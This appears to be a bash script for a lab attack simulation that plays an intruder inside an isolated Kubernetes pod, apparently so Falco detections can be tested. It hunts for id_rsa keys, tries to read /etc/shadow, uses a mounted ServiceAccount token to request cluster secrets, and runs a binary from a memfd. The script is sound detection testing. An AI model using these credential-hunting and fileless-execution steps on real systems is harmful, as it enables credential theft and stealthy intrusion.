#!/usr/bin/env bash
# M9 controlled attack simulation. Plays an attacker who has a shell in sec-lab/lab-target.
#
# Safety: only the isolated sec-lab namespace; only benign commands (id, find, a refused read, one HTTPS
# request that the API server answers 403, /bin/true executed from memory). No payload, no network beyond
# the API server (the only egress the lab's NetworkPolicy allows), nothing written outside the pod's /tmp.
#
# Runs with the platform-admin break-glass certificate of persona admin.pat (scripts/personas.sh) when it is
# valid, so the API audit log shows a named human opening the shell, as in the scenario of the worked incident
# (misused break-glass credential). Falls back to the default admin context.
# Prints the UTC start time (used by tests/m9/runtime.sh and the incident record).
set -u
cd "$(dirname "$0")/../.."
KC="$HOME/.sentinelcloud/personas/BREAKGLASS-admin.pat.kubeconfig"
if [ -f "$KC" ] && kubectl --kubeconfig "$KC" auth can-i create pods/exec -n sec-lab >/dev/null 2>&1; then
  K=(kubectl --kubeconfig "$KC"); who="admin.pat (break-glass certificate, group sentinel:platform-admins)"
else
  K=(kubectl); who="default admin context (persona kubeconfig missing or expired)"
fi
POD=$("${K[@]}" -n sec-lab get pods -l app.kubernetes.io/name=lab-target -o jsonpath='{.items[0].metadata.name}')
[ -n "$POD" ] || { echo "no lab-target pod in sec-lab (make gitops-bootstrap gitops-push?)"; exit 1; }
start=$(date -u +%FT%TZ)
echo "start=$start pod=sec-lab/$POD as=$who"
x() { "${K[@]}" -n sec-lab exec "$POD" -c app -- "$@"; }

echo "-- 1. interactive shell (kubectl exec -it, with a TTY)"
script -qec "${K[*]} -n sec-lab exec -it $POD -c app -- sh -c 'id; hostname; exit'" /dev/null | tr -d '\r' | sed 's/^/   /'

echo "-- 2. credential hunting: find private keys"
x find / -xdev -maxdepth 4 -name 'id_rsa*' 2>/dev/null | sed 's/^/   /'; echo "   (find finished)"

echo "-- 3. read /etc/shadow (refused: the pod runs as uid 10001)"
x cat /etc/shadow 2>&1 | sed 's/^/   /'

echo "-- 4. use the mounted ServiceAccount token against the Kubernetes API (anonymous if there is none)"
# Since INC-2026-12-11-01 the lab target has no token and no route to the API. An intruder would still try:
# the attempt (a TCP connect, blocked by the NetworkPolicy) is what Falco must detect.
x python -c '
import ssl, urllib.request, urllib.error
sa = "/var/run/secrets/kubernetes.io/serviceaccount"
headers, ctx = {}, ssl._create_unverified_context()
try:
    headers["Authorization"] = "Bearer " + open(sa + "/token").read()
    ctx = ssl.create_default_context(cafile=sa + "/ca.crt")
except OSError as e:
    print("   no token mounted:", e.strerror, "- trying anonymously")
req = urllib.request.Request("https://kubernetes.default.svc/api/v1/namespaces/sec-lab/secrets", headers=headers)
try:
    urllib.request.urlopen(req, context=ctx, timeout=5); print("   API answered 200 (unexpected)")
except urllib.error.HTTPError as e:
    print("   API answered", e.code, e.reason)
except Exception as e:
    print("   API not reachable:", type(e).__name__)
'

echo "-- 5. fileless execution: run /bin/true from a memfd (no file on disk)"
x python -c '
import os
fd = os.memfd_create("payload")
os.write(fd, open("/bin/true", "rb").read())
pid = os.fork()
if pid == 0:
    os.execv("/proc/self/fd/%d" % fd, ["payload"])
_, status = os.waitpid(pid, 0)
print("   memfd program exited with", os.waitstatus_to_exitcode(status))
'
echo "end=$(date -u +%FT%TZ)"
